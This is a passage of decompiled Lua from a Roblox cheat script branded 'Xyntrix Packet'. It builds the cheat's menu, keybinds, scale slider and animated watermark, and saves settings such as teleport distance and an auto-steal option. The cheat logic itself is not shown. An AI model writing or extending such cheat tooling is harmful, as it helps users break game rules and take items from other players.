				TextTransparency = v == t3.value16.mode and 0 or 0.45
			})
			n12 = k
		end

		local uDim210 = UDim2.fromOffset(3 + (n12 - 1) * t3.value41 / 3, 3)

		if p72 then
			t3.value74.Position = uDim210
		else
			local value742 = t3.value74
			local t11 = {
				Position = uDim210
			}
			local Back = Enum.EasingStyle.Back
			local v382 = nil
			local n13 = 0.35

			local function v384()
				local tween = t3.value2:Create(value742, TweenInfo.new(n13 or 0.2, Back or Enum.EasingStyle.Quad, v382 or Enum.EasingDirection.Out), t11)

				tween:Play()

				return tween
			end

			v382 = nil

			local _ = pcall(v384)
		end

		t3.value77.TextEditable = t3.value16.mode == t3.value13

		local value77 = t3.value77
		local value17 = t3.value17

		value77.Text = tostring(value17())

		local value772 = t3.value77
		local value30

		if t3.value16.mode == t3.value13 then
			value30 = t3.value30
		else
			value30 = false
		end

		value772.TextColor3 = value30 or Color3.fromRGB(190, 190, 215)
		t3.value93()
	end

	for k, v in pairs(t3.value76) do
		v.Activated:Connect(function()
			t3.value16.mode = k

			if t3.value18 then
				if t3.value18 then
					t3.value18 = false

					if t3.value19 then
						pcall(task.cancel, t3.value19)
					end

					if t3.value24 then
						pcall(t3.value24, false)
					end
				end

				t3.value25()
			end

			v372()

			local function v394()
				if not writefile then
					return
				end

				writefile(t3.value6, t3.value4:JSONEncode({
					Power = t3.value16.power,
					Keybind = t3.value16.key,
					Scale = t3.value16.scale,
					Image = t3.value16.bg,
					Locked = t3.value16.locked,
					Mode = t3.value16.mode,
					CFrameOn = t3.value16.cframeOn,
					CFrameStud = t3.value16.cframeStud,
					CFrameTime = t3.value16.cframeTime,
					CFrameKey = t3.value16.cframeKey,
					AutoBrainrot = t3.value16.autoBrainrot,
					AutoCFrameSteal = t3.value16.autoCFrameSteal
				}))
			end

			pcall(v394)
		end)
	end

	t3.value77.FocusLost:Connect(function()
		if t3.value16.mode ~= t3.value13 then
			v372(true)

			return
		end

		local gsub = string.gsub
		local Text = t3.value77.Text
		local v397 = tonumber(gsub(Text, "[^%d]", ""))

		t3.value16.power = math.clamp(math.floor(v397 or t3.value16.power), t3.value8, t3.value9)

		local function v398()
			if not writefile then
				return
			end

			writefile(t3.value6, t3.value4:JSONEncode({
				Power = t3.value16.power,
				Keybind = t3.value16.key,
				Scale = t3.value16.scale,
				Image = t3.value16.bg,
				Locked = t3.value16.locked,
				Mode = t3.value16.mode,
				CFrameOn = t3.value16.cframeOn,
				CFrameStud = t3.value16.cframeStud,
				CFrameTime = t3.value16.cframeTime,
				CFrameKey = t3.value16.cframeKey,
				AutoBrainrot = t3.value16.autoBrainrot,
				AutoCFrameSteal = t3.value16.autoCFrameSteal
			}))
		end

		pcall(v398)
		v372(true)
	end)
	t3.value96 = nil
	t3.value82.Activated:Connect(function()
		t3.value96 = "key"
		t3.value82.Text = "..."
	end)
	t3.value83.Activated:Connect(function()
		t3.value96 = "cf"
		t3.value83.Text = "..."
	end)
	v213(t3.value1.InputBegan:Connect(function(input, gameProcessed)
		if t3.value96 then
			if input.UserInputType ~= Enum.UserInputType.Keyboard then
				return
			end

			if t3.value96 == "key" then
				t3.value16.key = input.KeyCode.Name
				t3.value82.Text = t3.value16.key
			else
				t3.value16.cframeKey = input.KeyCode.Name
				t3.value83.Text = t3.value16.cframeKey
			end

			t3.value96 = nil
			t3.value93()

			local function v399()
				if not writefile then
					return
				end

				writefile(t3.value6, t3.value4:JSONEncode({
					Power = t3.value16.power,
					Keybind = t3.value16.key,
					Scale = t3.value16.scale,
					Image = t3.value16.bg,
					Locked = t3.value16.locked,
					Mode = t3.value16.mode,
					CFrameOn = t3.value16.cframeOn,
					CFrameStud = t3.value16.cframeStud,
					CFrameTime = t3.value16.cframeTime,
					CFrameKey = t3.value16.cframeKey,
					AutoBrainrot = t3.value16.autoBrainrot,
					AutoCFrameSteal = t3.value16.autoCFrameSteal
				}))
			end

			pcall(v399)
		else
			if gameProcessed or t3.value1:GetFocusedTextBox() then
				return
			end

			if input.KeyCode.Name == t3.value16.key then
				t3.value95(not t3.value18)
			end

			if input.KeyCode.Name ~= t3.value16.cframeKey then
				return
			end

			t3.value16.cframeOn = not t3.value16.cframeOn
			pcall(t3.value79)

			local function v400()
				if not writefile then
					return
				end

				writefile(t3.value6, t3.value4:JSONEncode({
					Power = t3.value16.power,
					Keybind = t3.value16.key,
					Scale = t3.value16.scale,
					Image = t3.value16.bg,
					Locked = t3.value16.locked,
					Mode = t3.value16.mode,
					CFrameOn = t3.value16.cframeOn,
					CFrameStud = t3.value16.cframeStud,
					CFrameTime = t3.value16.cframeTime,
					CFrameKey = t3.value16.cframeKey,
					AutoBrainrot = t3.value16.autoBrainrot,
					AutoCFrameSteal = t3.value16.autoCFrameSteal
				}))
			end

			pcall(v400)
		end
	end))

	local function v401(p73)
		local value16 = t3.value16
		local v403 = (0.6 + p73 * 0.7) * 100 + 0.5

		value16.scale = math.floor(v403) / 100

		local value84 = t3.value84
		local v405 = t3.value16.scale * 100

		value84.Text = math.floor(v405) .. "%"
		t3.value86.Size = UDim2.new(p73, 0, 1, 0)
		t3.value87.Position = UDim2.new(p73, 0, 0.5, 0)
		t3.value44.Scale = t3.value16.scale
	end

	t3.value97 = false
	TextButton.InputBegan:Connect(function(input)
		if not (input.UserInputType == Enum.UserInputType.MouseButton1 and true or input.UserInputType == Enum.UserInputType.Touch) then
			return
		end

		t3.value97 = true

		local v406 = v401
		local v407 = input.Position.X - t3.value85.AbsolutePosition.X
		local X = t3.value85.AbsoluteSize.X
		local v409 = v407 / math.max(X, 1)

		v406((math.clamp(v409, 0, 1)))
	end)

	local InputEnded = t3.value1.InputEnded

	v213(InputEnded.Connect(InputEnded, function(p74)
		local v411 = p74.UserInputType == Enum.UserInputType.MouseButton1 and true or p74.UserInputType == Enum.UserInputType.Touch

		if v411 then
			v411 = t3.value97
		end

		if not v411 then
			return
		end

		t3.value97 = false

		local function v412()
			if not writefile then
				return
			end

			writefile(t3.value6, t3.value4:JSONEncode({
				Power = t3.value16.power,
				Keybind = t3.value16.key,
				Scale = t3.value16.scale,
				Image = t3.value16.bg,
				Locked = t3.value16.locked,
				Mode = t3.value16.mode,
				CFrameOn = t3.value16.cframeOn,
				CFrameStud = t3.value16.cframeStud,
				CFrameTime = t3.value16.cframeTime,
				CFrameKey = t3.value16.cframeKey,
				AutoBrainrot = t3.value16.autoBrainrot,
				AutoCFrameSteal = t3.value16.autoCFrameSteal
			}))
		end

		pcall(v412)
	end))
	v213(t3.value1.InputChanged:Connect(function(input)
		local value97 = t3.value97

		if value97 then
			value97 = input.UserInputType == Enum.UserInputType.MouseMovement and true or input.UserInputType == Enum.UserInputType.Touch
		end

		if not value97 then
			return
		end

		local v414 = v401
		local v415 = input.Position.X - t3.value85.AbsolutePosition.X
		local X = t3.value85.AbsoluteSize.X
		local v417 = v415 / math.max(X, 1)

		v414((math.clamp(v417, 0, 1)))
	end))
	t3.value98 = nil
	t3.value99 = nil
	t3.value100 = nil
	Frame2.InputBegan:Connect(function(input)
		local locked = t3.value16.locked
		local Position, Position2

		if locked then
			if not locked then
				Position = input.Position
				Position2 = t3.value43.Position
				t3.value98 = true
				t3.value99 = Position
				t3.value100 = Position2
			end

			return
		end

		local v421 = input.UserInputType == Enum.UserInputType.MouseButton1 and true or input.UserInputType == Enum.UserInputType.Touch

		locked = not v421

		if not locked then
			Position = input.Position
			Position2 = t3.value43.Position
			t3.value98 = true
			t3.value99 = Position
			t3.value100 = Position2
		end
	end)
	v213(t3.value1.InputChanged:Connect(function(input)
		local value98 = t3.value98

		if value98 then
			value98 = input.UserInputType == Enum.UserInputType.MouseMovement and true or input.UserInputType == Enum.UserInputType.Touch
		end

		if not value98 then
			return
		end

		local v423 = input.Position - t3.value99

		t3.value43.Position = UDim2.new(t3.value100.X.Scale, t3.value100.X.Offset + v423.X, t3.value100.Y.Scale, t3.value100.Y.Offset + v423.Y)
	end))
	v213(t3.value1.InputEnded:Connect(function(input)
		local value98 = t3.value98

		if not value98 then
			return
		end

		value98 = input.UserInputType == Enum.UserInputType.MouseButton1 and true or input.UserInputType == Enum.UserInputType.Touch
	end))
	t3.value101 = false

	local function v425(p75, p76)
		t3.value16.minimized = p75
		t3.value58.Text = p75 and "+" or "-"

		local value39

		if p75 then
			value39 = t3.value39
		else
			value39 = p75
		end

		local value40 = value39 or t3.value40

		if p76 then
			t3.value43.Size = UDim2.fromOffset(t3.value38, value40)
			t3.value59.Visible = not p75

			return
		end

		if p75 then
			local value59 = t3.value59
			local t12 = {
				GroupTransparency = 1
			}
			local v430 = nil
			local n14 = 0.15
			local v432 = nil

			local function v433()
				local tween = t3.value2:Create(value59, TweenInfo.new(n14 or 0.2, v432 or Enum.EasingStyle.Quad, v430 or Enum.EasingDirection.Out), t12)

				tween:Play()

				return tween
			end

			v430 = nil

			local _ = pcall(v433)

			local function v437()
				if not t3.value16.minimized then
					return
				end

				t3.value59.Visible = false
			end

			task.delay(0.16, v437)
		else
			t3.value59.Visible = true

			local function v438()
				if t3.value16.minimized then
					return
				end

				local value59 = t3.value59
				local t13 = {
					GroupTransparency = 0
				}
				local v441 = nil
				local n15 = 0.3
				local v443 = nil

				local function v444()
					local tween = t3.value2:Create(value59, TweenInfo.new(n15 or 0.2, v443 or Enum.EasingStyle.Quad, v441 or Enum.EasingDirection.Out), t13)

					tween:Play()

					return tween
				end

				v441 = nil

				local _ = pcall(v444)
			end

			task.delay(0.12, v438)
		end

		v207(t3.value43, 0.4, {
			Size = UDim2.fromOffset(t3.value38, value40)
		}, Enum.EasingStyle.Quart)
	end

	t3.value58.Activated:Connect(function()
		if t3.value101 then
			return
		end

		v425(not t3.value16.minimized)
		task.delay(0.45, function() end)
	end)

	local Frame9 = v135("Frame", {
		Name = "WM",
		AnchorPoint = Vector2.new(0.5, 1),
		Position = UDim2.new(0.5, 0, 1, -10),
		Size = UDim2.fromOffset(150, 20),
		BackgroundTransparency = 1,
		ZIndex = 50
	}, t3.value42)

	t3.value102 = v135("ImageLabel", {
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromOffset(10, 10),
		Size = UDim2.fromOffset(26, 26),
		BackgroundTransparency = 1,
		ImageTransparency = 0.75,
		ScaleType = Enum.ScaleType.Fit,
		ZIndex = 50
	}, Frame9)
	t3.value103 = v135("ImageLabel", {
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromOffset(10, 10),
		Size = UDim2.fromOffset(16, 16),
		BackgroundTransparency = 1,
		ImageTransparency = 0.35,
		ScaleType = Enum.ScaleType.Fit,
		ZIndex = 51
	}, Frame9)
	t3.value104 = v135("UIScale", {
		Scale = 1
	}, t3.value103)
	t3.value105 = v135("TextLabel", {
		Position = UDim2.fromOffset(24, 0),
		Size = UDim2.fromOffset(126, 20),
		BackgroundTransparency = 1,
		Text = "discord.gg/xyntrix",
		Font = Enum.Font.GothamBlack,
		TextSize = 12,
		TextColor3 = t3.value30,
		TextTransparency = 0.12,
		TextXAlignment = Enum.TextXAlignment.Left,
		ZIndex = 51
	}, Frame9)
	v135("UIStroke", {
		Color = Color3.new(0, 0, 0),
		Thickness = 1.2,
		Transparency = 0.45
	}, t3.value105)
	t3.value106 = v135("UIGradient", {
		Color = ColorSequence.new({ ColorSequenceKeypoint.new(0, t3.value35), ColorSequenceKeypoint.new(0.5, t3.value30), ColorSequenceKeypoint.new(1, t3.value36) })
	}, t3.value105)
	v215(t2.value1, "logo", s2, function(p77)
		if not p77 then
			return
		end

		t3.value52.Image = p77

		local value103 = t3.value103
		local value102 = t3.value102

		value103.Image = p77
		value102.Image = p77

		local value522 = t3.value52
		local t14 = {
			ImageTransparency = 0
		}
		local v453 = nil
		local n16 = 0.5
		local v455 = nil

		local function v456()
			local tween = t3.value2:Create(value522, TweenInfo.new(n16 or 0.2, v455 or Enum.EasingStyle.Quad, v453 or Enum.EasingDirection.Out), t14)

			tween:Play()

			return tween
		end

		v453 = nil

		local _ = pcall(v456)
	end)

	if t2.value2 ~= "" then
		v215(t2.value2, "bg", nil, function(p78)
			if not p78 then
				return
			end

			t3.value46.Image = p78

			local value46 = t3.value46
			local t15 = {
				ImageTransparency = 0
			}
			local v462 = nil
			local n17 = 0.9
			local v464 = nil

			local function v465()
				local tween = t3.value2:Create(value46, TweenInfo.new(n17 or 0.2, v464 or Enum.EasingStyle.Quad, v462 or Enum.EasingDirection.Out), t15)

				tween:Play()

				return tween
			end

			v462 = nil

			local _ = pcall(v465)
		end)
	end

	t3.value107 = os.clock()
	v213(unpack_({ RunService.RenderStepped:Connect(function()
			if not t3.value42.Parent then
				return
			end

			local v469 = os.clock() - t3.value107

			t3.value45.Rotation = v469 * 60 % 360
			t3.value51.Rotation = v469 * 120 % 360
			t3.value50.Rotation = -(v469 * 90) % 360

			local value492 = t3.value49
			local v471 = v469 * 2.2

			value492.BackgroundTransparency = 0.68 + math.sin(v471) * 0.12

			local value54 = t3.value54
			local vector2New = Vector2.new
			local v474 = v469 * 1.4

			value54.Offset = vector2New(math.sin(v474) * 0.5, 0)

			local value53 = t3.value53
			local v476 = v469 * 2

			value53.Scale = 1 + math.sin(v476) * 0.03

			local value106 = t3.value106
			local vector2New2 = Vector2.new
			local v479 = v469 * 1.6

			value106.Offset = vector2New2(math.sin(v479) * 0.6, 0)

			local value104 = t3.value104
			local v481 = v469 * 2.4

			value104.Scale = 1 + math.sin(v481) * 0.08

			local value102 = t3.value102
			local v483 = v469 * 2.4

			value102.ImageTransparency = 0.72 + math.sin(v483) * 0.08

			local value105 = t3.value105
			local uDim210 = UDim2.fromOffset
			local v486 = v469 * 2

			value105.Position = uDim210(24, math.sin(v486) * 1)

			local value46 = t3.value46
			local uDim211 = UDim2.fromScale
			local v489 = v469 * 0.2
			local v490 = math.sin(v489) * 0.02 + 0.5
			local v491 = v469 * 0.17

			value46.Position = uDim211(v490, math.cos(v491) * 0.02 + 0.5)

			local v492, v493, v494 = ipairs(t3.value47)

			while true do
				local v495

				v494, v495 = v492(v493, v494)

				if not v494 then
					break
				end

				local uDim212 = UDim2.fromScale
				local v497 = v469 * 0.23 + v494 * 2.1
				local v498 = math.sin(v497) * 0.45 + 0.5
				local v499 = v469 * 0.19 + v494 * 1.7

				v495.Position = uDim212(v498, math.cos(v499) * 0.42 + 0.5)
			end

			local v500, v501, v502 = ipairs(t3.value48)

			while true do
				local v503

				v502, v503 = v500(v501, v502)

				if not v502 then
					break
				end

				local v504 = (v469 * v503.sp + v503.ph) % 1
				local f = v503.f
				local uDim2New2 = UDim2.new
				local x = v503.x
				local v508 = v469 + v503.ph * 6

				f.Position = uDim2New2(x, math.sin(v508) * 6, 1 - v504, 0)

				local f2 = v503.f
				local v510 = v504 * 3.141592653589793

				f2.BackgroundTransparency = 1 - math.sin(v510) * 0.7
			end

			t3.value73.Position = UDim2.new(-0.15 + v469 % 2.4 / 2.4 * 1.4, 0, 0.5, 0)

			if t3.value18 then
				local v511 = v469 * 5
				local v512 = math.sin(v511) * 0.5 + 0.5

				t3.value68.Thickness = 1.5 + v512 * 1.8
				t3.value56.BackgroundTransparency = v512 * 0.6
				t3.value71.Rotation = v469 * 200 % 360
			else
				local value68 = t3.value68
				local value562 = t3.value56

				value68.Thickness = 1.5
				value562.BackgroundTransparency = 0
				t3.value71.Rotation = 0
			end

			local value89 = t3.value89

			if value89 then
				value89 = t3.value89.Parent
			end

			local v516, textTransparency, v518, textTransparency2

			if not value89 then
				v591 = t3.value82

				if t3.value96 == "key" then
					v516 = v469 * 10
					textTransparency = math.sin(v516) * 0.5 + 0.5
				else
					textTransparency = false
				end

				v591.TextTransparency = textTransparency or 0
				v592 = t3.value83

				if t3.value96 == "cf" then
					v518 = v469 * 10
					textTransparency2 = math.sin(v518) * 0.5 + 0.5 or 0
				else
					textTransparency2 = 0
				end

				v592.TextTransparency = textTransparency2

				return
			end

			local value892 = t3.value89
			local vector3New = Vector3.new
			local v522 = v469 * 2

			value892.StudsOffset = vector3New(0, math.sin(v522) * 0.1 + 2.8, 0)

			if not t3.value91 then
				v591 = t3.value82

				if t3.value96 == "key" then
					v516 = v469 * 10
					textTransparency = math.sin(v516) * 0.5 + 0.5
				else
					textTransparency = false
				end

				v591.TextTransparency = textTransparency or 0
				v592 = t3.value83

				if t3.value96 == "cf" then
					v518 = v469 * 10
					textTransparency2 = math.sin(v518) * 0.5 + 0.5 or 0
				else
					textTransparency2 = 0
				end

				v592.TextTransparency = textTransparency2

				return
			end

			local value91 = t3.value91
			local vector2New3 = Vector2.new
			local v525 = v469 * 1.8

			value91.Offset = vector2New3(math.sin(v525) * 0.6, 0)

			local value824 = t3.value82

			if t3.value96 == "key" then
				v516 = v469 * 10
				textTransparency = math.sin(v516) * 0.5 + 0.5
			else
				textTransparency = false
			end

			value824.TextTransparency = textTransparency or 0

			local value834 = t3.value83

			if t3.value96 == "cf" then
				v518 = v469 * 10
				textTransparency2 = math.sin(v518) * 0.5 + 0.5 or 0
			else
				textTransparency2 = 0
			end

			value834.TextTransparency = textTransparency2
		end) }))
	pcall(v229)
	v372(true)
	t3.value94()
	t3.value93()
	v401((t3.value16.scale - 0.6) / 0.7)
	t3.value44.Scale = 0.8
	v425(t3.value16.minimized, true)
	t3.value59.GroupTransparency = 1
	v207(t3.value44, 0.6, {
		Scale = t3.value16.scale
	}, Enum.EasingStyle.Back)
	task.delay(0.15, function()
		if t3.value16.minimized then
			return
		end

		local value59 = t3.value59
		local t16 = {
			GroupTransparency = 0
		}
		local v530 = nil
		local n18 = 0.45
		local v532 = nil

		local function v533()
			local tween = t3.value2:Create(value59, TweenInfo.new(n18 or 0.2, v532 or Enum.EasingStyle.Quad, v530 or Enum.EasingDirection.Out), t16)

			tween:Play()

			return tween
		end

		v530 = nil

		local _ = pcall(v533)
	end)
	v9()._AMwZ_PK_STOP = function()
		pcall(v229)

		for _, v in ipairs(t3.value10) do
			pcall(function()
				v:Disconnect()
			end)
		end

		local function v539()
			t3.value42:Destroy()
		end

		pcall(v539)
	end

	local print_ = print
	local power = t3.value16.power

	print_("[AMwZ] Xyntrix Packet READY | power=" .. tostring(power))
end)
local t1 = {
	value1 = ok,
	value2 = value2
}

if t1.value1 then
	print("[AMwZ] LOAD OK")
else
	local print_ = print
	local value22 = t1.value2

	print_("[AMwZ] LOAD FAILED | " .. tostring(value22))
end